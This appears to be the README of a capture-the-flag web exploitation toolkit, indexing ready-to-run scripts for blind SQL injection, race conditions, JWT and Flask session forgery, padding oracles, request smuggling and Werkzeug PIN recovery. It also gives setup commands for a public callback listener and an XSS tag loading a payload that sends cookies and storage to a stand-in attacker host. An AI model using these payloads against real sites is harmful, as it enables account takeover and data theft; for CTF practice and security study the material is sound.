# scripts — ready-to-run exploit templates

Copy one, edit the marked part, run. All are stdlib-only unless noted. Each was tested locally on 2026-12-10
(Python 3.14); what the test covered is in the last column.

| Script | Use it for | Needs | Tested |
|---|---|---|---|
| [http_session.py](http_session.py) | Skeleton: session, Burp proxy switch (`BURP=1`), register/login, CSRF-token grab, flag regex | requests | against a local Flask app |
| [blind_extract.py](blind_extract.py) | Blind SQLi / NoSQL / any yes-no oracle: binary search per char, prefix mode, time-based wrapper | — | self-test on in-memory SQLite |
| [race.py](race.py) | Race conditions: `h2` (one HTTP/2 connection), `sync` (HTTP/1.1 last-byte sync), `threads` | httpx+h2 for `h2` | `sync` and `threads` won a local TOCTOU 15/15; `h2` only run against an HTTP/1.1 server (falls back with a warning) |
| [exfil_server.py](exfil_server.py) | Callback listener: logs everything, decodes base64, CORS open, `/r` redirect, `/sleep`, `/status/N`, serves `www/` | — | curl against it: log, redirect, file serve, traversal blocked |
| [www/xss.js](www/xss.js) | XSS payload: cookie, storage, DOM, same-origin fetches → listener | exfil_server | syntax only (`node --check`) |
| [www/bot.html](www/bot.html) | Page to hand to an admin bot: XSS redirect, CSRF form, JSON CSRF, postMessage, XS-leak probes | exfil_server | not run in a browser |
| [smuggle.py](smuggle.py) | Exact-bytes sender, CL.TE / TE.CL builders | — | builders dry-run; `send()` against a local server. No smuggling lab |
| [jwt_forge.py](jwt_forge.py) | JWT decode, `alg:none`, re-sign, RS256→HS256 confusion, wordlist crack, header injection (`kid`, `jku`) | — | reproduces the jwt.io reference token; crack finds its secret |
| [flask_session.py](flask_session.py) | Flask session decode / forge / crack / verify | — | Flask 3.1.3 accepts the forged cookie |
| [hash_ext.py](hash_ext.py) | Hash length extension for md5 / sha1 / sha256 (`H(secret‖data)`) | — | verified against hashlib for 7 secret lengths × 3 hashes |
| [padding_oracle.py](padding_oracle.py) | CBC padding oracle: decrypt and forge | pycryptodome for the self-test only | decrypts and forges against a local AES oracle |
| [werkzeug_pin.py](werkzeug_pin.py) | Werkzeug debugger PIN from leaked files | — | matches Werkzeug 3.1.9's own PIN and cookie name |

## Listener in 20 seconds

```bash
python3 exfil_server.py 8000
```

```bash
cloudflared tunnel --url http://localhost:8000
```

Then use the printed `https://….trycloudflare.com` as `ATT`:
`<script src=https://ATT/www/xss.js></script>` or submit `https://ATT/www/bot.html` to the bot.

## Self-tests

```bash
for f in blind_extract hash_ext padding_oracle werkzeug_pin; do python3 $f.py; done
```
